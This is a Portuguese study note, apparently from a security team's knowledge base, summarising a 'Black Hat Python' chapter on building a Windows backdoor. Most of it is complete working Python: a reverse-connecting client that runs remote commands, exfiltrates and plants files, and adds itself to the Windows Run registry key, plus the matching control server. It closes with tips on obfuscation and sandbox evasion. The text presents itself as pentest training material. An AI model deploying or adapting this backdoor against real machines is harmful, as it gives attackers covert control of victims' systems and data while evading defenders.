---
tipo: referência
notion_id: 1c3b843c69aa8186864ce960b82e109a
fonte_url: https://app.notion.com/p/1c3b843c69aa8186864ce960b82e109a
titulo_original: Capítulo 8 - Criando um Backdoor para Windows
caminho_original:
- GDS Defence
- Conteúdo
- 'Biblioteca '
- Biblioteca
- Black Hat Python
- Capítulos
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:46:52.323Z'
tags:
- area/programacao-e-automacao
- tipo/referencia
- origem/gds-defence
- tecnologia/windows
- estudo/capitulo
- tema/sistemas-operacionais
- tecnologia/python
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Biblioteca/Biblioteca/Black Hat Python/Capítulos/Capítulo 8 - Criando um Backdoor para Windows 1c3b843c69aa8186864ce960b82e109a.md
cobertura_conteudo: completa
responsavel: gds_area_04
estado_pendencia: sem_pendencias_identificadas
pendencias: []
areas_de_origem:
- 03 - Sistemas e endpoints
papel_estudo: capitulo
obra: Black Hat Python
capitulo: 8
areas_relacionadas:
- area/sistemas-e-endpoints
ordem_leitura: 16
---
# 08 - Criando um Backdoor para Windows

[[04 - Programação e automação/Livros/Black Hat Python/00 - Índice - Black Hat Python|Black Hat Python]]  ·  [[04 - Programação e automação/Livros/Black Hat Python/07 - Criando um Trojan Controlado pelo GitHub|← Anterior]]  ·  [[04 - Programação e automação/Livros/Black Hat Python/09 - Espionagem de Rede com Scapy|Próximo →]]

Capítulo: 8
Tópico: Malware

# **Capítulo 8: Criando um Backdoor para Windows**

Um backdoor é uma ferramenta que permite a um invasor obter acesso remoto a uma máquina comprometida, geralmente sem o conhecimento do usuário. Neste capítulo, vamos explorar como construir um backdoor básico em Python, voltado especificamente para sistemas Windows. Ele será capaz de executar comandos remotamente, transferir arquivos e manter uma conexão estável com o atacante.

**Objetivos deste capítulo:**

- Criar um backdoor funcional que se conecta de volta ao atacante.
- Executar comandos do sistema operacional remotamente.
- Implementar transferência de arquivos.
- Configurar persistência no Windows.

## **Visão Geral do Backdoor**

O backdoor será um programa cliente-servidor, onde a vítima (cliente) se conecta ao servidor (atacante). O atacante, então, poderá enviar comandos ao backdoor, que executará esses comandos e enviará a resposta de volta ao servidor.

**Arquitetura do Backdoor:**

1. **Conexão Reversa:** O backdoor inicia a conexão com o servidor de controle (máquina do atacante).
2. **Execução de Comandos:** O atacante envia comandos, e o backdoor os executa na máquina da vítima.
3. **Transferência de Arquivos:** O backdoor poderá enviar e receber arquivos do servidor.
4. **Persistência:** O backdoor será configurado para reiniciar automaticamente após a reinicialização do sistema da vítima.

## **Criando o Servidor de Controle**

O servidor de controle (máquina do atacante) é responsável por receber conexões do backdoor, enviar comandos e processar a resposta. O exemplo a seguir cria um servidor simples em Python que aguarda conexões e envia comandos:

```python
import socket

def server_loop():
    # Define o IP e a porta que o servidor vai escutar
    bind_ip = "0.0.0.0"
    bind_port = 9999

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.bind((bind_ip, bind_port))
    server.listen(5)

    print(f"[*] Escutando em {bind_ip}:{bind_port}")

    while True:
        client_socket, addr = server.accept()
        print(f"[*] Conexão aceita de {addr[0]}:{addr[1]}")

        # Manipula o cliente conectado
        handle_client(client_socket)

def handle_client(client_socket):
    while True:
        # Envia um comando para o cliente
        command = input("Comando > ")
        if command == "sair":
            client_socket.close()
            break

        client_socket.send(command.encode())

        # Recebe e exibe a resposta do comando
        response = client_socket.recv(4096)
        print(response.decode())

server_loop()
```

Neste código:

- O servidor escuta na porta 9999.
- Quando uma conexão é estabelecida, o servidor envia comandos ao cliente (backdoor) e recebe as respostas.
- O servidor pode encerrar a conexão com o comando "sair".

## **Criando o Backdoor para Windows**

Agora vamos criar o código do backdoor que será executado na máquina da vítima. Ele se conectará ao servidor de controle e aguardará por comandos.

```python
import socket
import subprocess
import os

def connect_to_server():
    server_ip = "192.168.1.100"  # IP do servidor de controle
    server_port = 9999

    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client.connect((server_ip, server_port))

    while True:
        # Recebe o comando do servidor
        command = client.recv(1024).decode()

        if command.lower() == "sair":
            client.close()
            break

        # Executa o comando
        if command.startswith("cd"):
            try:
                os.chdir(command.strip("cd "))
                client.send(b"Diretório alterado.")
            except Exception as e:
                client.send(f"Erro: {str(e)}".encode())
        else:
            output = subprocess.getoutput(command)
            client.send(output.encode())

connect_to_server()
```

Neste código:

- O backdoor se conecta ao servidor de controle no endereço IP e porta especificados.
- Ele aguarda comandos do servidor e os executa usando `subprocess.getoutput()`.
- Caso o comando seja "sair", a conexão é fechada.

## **Transferência de Arquivos**

Agora, vamos adicionar funcionalidade de transferência de arquivos ao backdoor. Isso permitirá que o atacante faça upload e download de arquivos entre o servidor e o cliente.

## **Download de Arquivos (do cliente para o servidor):**

O seguinte código será adicionado ao backdoor para permitir que o servidor faça download de arquivos da máquina da vítima:

```python
import base64

def download_file(client_socket, file_path):
    try:
        with open(file_path, "rb") as f:
            file_data = f.read()
            client_socket.send(base64.b64encode(file_data))
    except Exception as e:
        client_socket.send(f"Erro: {str(e)}".encode())
```

No servidor, o atacante pode solicitar o download de um arquivo usando um comando como `download <caminho_do_arquivo>`. O arquivo será lido e enviado de volta em formato base64.

## **Upload de Arquivos (do servidor para o cliente):**

Para permitir upload de arquivos do servidor para o cliente (vítima), adicione o seguinte código:

```python
def upload_file(client_socket, file_path):
    file_data = client_socket.recv(4096)
    try:
        with open(file_path, "wb") as f:
            f.write(base64.b64decode(file_data))
        client_socket.send(b"Arquivo salvo com sucesso.")
    except Exception as e:
        client_socket.send(f"Erro: {str(e)}".encode())
```

No servidor, o atacante pode enviar arquivos com um comando como `upload <caminho_do_arquivo>`, e o backdoor irá salvar o arquivo na máquina da vítima.

## **Adicionando Persistência**

Agora que o backdoor está funcional, podemos adicionar uma técnica de persistência. O objetivo da persistência é garantir que o backdoor seja executado novamente toda vez que o sistema for reiniciado. No Windows, podemos conseguir isso adicionando o backdoor ao registro para que ele seja executado no login do usuário.

Aqui está o código para adicionar o backdoor ao registro do Windows:

```python
import winreg

def persist():
    # Define o caminho do executável
    file_path = os.path.abspath(__file__)

    # Adiciona o programa ao registro para execução automática
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, "Backdoor", 0, winreg.REG_SZ, file_path)
    winreg.CloseKey(key)
```

Esta função utiliza o módulo `winreg` para adicionar uma entrada no registro do Windows, fazendo com que o backdoor seja executado automaticamente quando o sistema inicializar.

## **Código Completo do Backdoor**

Aqui está o código completo do backdoor, com todas as funcionalidades de execução de comandos, transferência de arquivos e persistência:

```python
import socket
import subprocess
import os
import base64
import winreg

def connect_to_server():
    server_ip = "192.168.1.100"  # IP do servidor de controle
    server_port = 9999

    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client.connect((server_ip, server_port))

    while True:
        command = client.recv(1024).decode()

        if command.lower() == "sair":
            client.close()
            break

        elif command.startswith("download"):
            _, file_path = command.split(" ")
            download_file(client, file_path)

        elif command.startswith("upload"):
            _, file_path = command.split(" ")
            upload_file(client, file_path)

        elif command.startswith("cd"):
            try:
                os.chdir(command.strip("cd "))
                client.send(b"Diretório alterado.")
            except Exception as e:
                client.send(f"Erro: {str(e)}".encode())
        else:
            output = subprocess.getoutput(command)
            client.send(output.encode())

def download_file(client_socket, file_path):
    try:
        with open(file_path, "rb") as f:
            file_data = f.read()
            client_socket.send(base64.b64encode(file_data))
    except Exception as e:
        client_socket.send(f"Erro: {str(e)}".encode())

def upload_file(client_socket, file_path):
    file_data = client_socket.recv(4096)
    try:
        with open(file_path, "wb") as f:
            f.write(base64.b64decode(file_data))
        client_socket.send(b"Arquivo salvo com sucesso.")
    except Exception as e:
        client_socket.send(f"Erro: {str(e)}".encode())

def persist():
    file_path = os.path.abspath(__file__)
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, "Backdoor", 0, winreg.REG_SZ, file_path)
    winreg.CloseKey(key)

if __name__ == "__main__":
    persist()
    connect_to_server()
```

O código completo do backdoor implementa várias funcionalidades importantes, como a execução de comandos, transferência de arquivos e persistência no Windows, conforme visto anteriormente. Agora, vamos revisar a última parte deste capítulo e abordar a configuração adicional e algumas considerações importantes de segurança.

## **Testando o Backdoor**

Depois de concluir a implementação do código do backdoor, o próximo passo é testá-lo em um ambiente seguro, como uma máquina virtual Windows. A configuração é a seguinte:

1. **Servidor de Controle**: O servidor de controle pode ser executado em uma máquina Linux ou em outra máquina Windows que você controla. Ele receberá a conexão do cliente (backdoor) e permitirá que você envie comandos e receba respostas.
2. **Cliente Backdoor**: O backdoor será executado na máquina da vítima, ou seja, na máquina em que você deseja testar. Para esse propósito, é recomendável usar uma máquina virtual Windows, configurada para não interferir com outros sistemas.
3. **Conexão de Rede**: Certifique-se de que ambos os sistemas (servidor e cliente) podem se comunicar pela rede. Se estiver utilizando máquinas virtuais, garanta que elas estão na mesma rede local ou configure redirecionamento de portas corretamente.

## **Executando o Servidor de Controle**

No lado do servidor, execute o código do servidor de controle que escutará na porta 9999 e aguardará por conexões do backdoor:

```bash
python servidor.py
```

Assim que o servidor estiver em execução, ele ficará aguardando por conexões de clientes.

### **Executando o Backdoor no Windows**

No lado do cliente (máquina Windows), execute o backdoor compilado ou o script Python. O backdoor tentará se conectar ao servidor de controle e aguardará comandos.

## **Persistência no Windows**

A função `persist()` garante que o backdoor seja executado automaticamente sempre que o sistema Windows for inicializado. Isso é feito adicionando uma entrada no registro do Windows na chave `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run`, que especifica programas a serem executados no login do usuário.

Aqui estão os passos para verificar e confirmar a persistência:

1. **Verificar o Registro**: Após executar o backdoor, abra o Editor de Registro do Windows (usando `regedit`) e navegue até a chave:
    
    ```mathematica
    HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
    ```
    
    Verifique se o nome do backdoor (por exemplo, "Backdoor") foi adicionado com o caminho correto para o executável.
    
2. **Testar a Persistência**: Reinicie o sistema para verificar se o backdoor será executado automaticamente após o login.

### **Protegendo o Backdoor**

Embora o exemplo acima funcione, é importante implementar medidas adicionais de segurança e ofuscação para garantir que o backdoor seja mais difícil de detectar em ambientes reais de teste, como:

- **Criptografia de Comunicação**: Para garantir que os dados transmitidos entre o backdoor e o servidor não sejam interceptados em texto simples, você pode usar criptografia TLS para proteger o tráfego de rede.
- **Ofuscação do Código**: O código do backdoor pode ser ofuscado para dificultar a análise. Ferramentas como PyInstaller podem ser usadas para compilar o código Python em um executável, e outras técnicas de ofuscação podem ser aplicadas.
- **Verificação de Ambiente Virtual**: O backdoor pode incluir verificações para garantir que ele não está sendo executado em uma máquina virtual ou ambiente sandbox, onde poderia ser detectado ou analisado.

### **Conclusão**

Este capítulo mostrou como criar um backdoor funcional e relativamente simples para sistemas Windows. Embora estejamos usando Python, que é uma linguagem de alto nível, o conceito básico de criação de backdoors pode ser adaptado a outras linguagens de programação e plataformas. A principal lição aqui é a flexibilidade de Python para construir ferramentas de ataque e como essas ferramentas podem ser integradas com funcionalidades avançadas de comunicação, persistência e manipulação de arquivos.

Em um ambiente de teste de penetração, backdoors como este podem ser usados para simular ataques reais, permitindo que você compreenda melhor as defesas da rede e dos sistemas que está testando. No entanto, é fundamental lembrar que essas técnicas devem ser usadas apenas para fins éticos, com autorização e dentro de ambientes controlados.

Nos próximos capítulos, vamos explorar outras técnicas avançadas de exploração e desenvolvimento de ferramentas para testes de penetração.
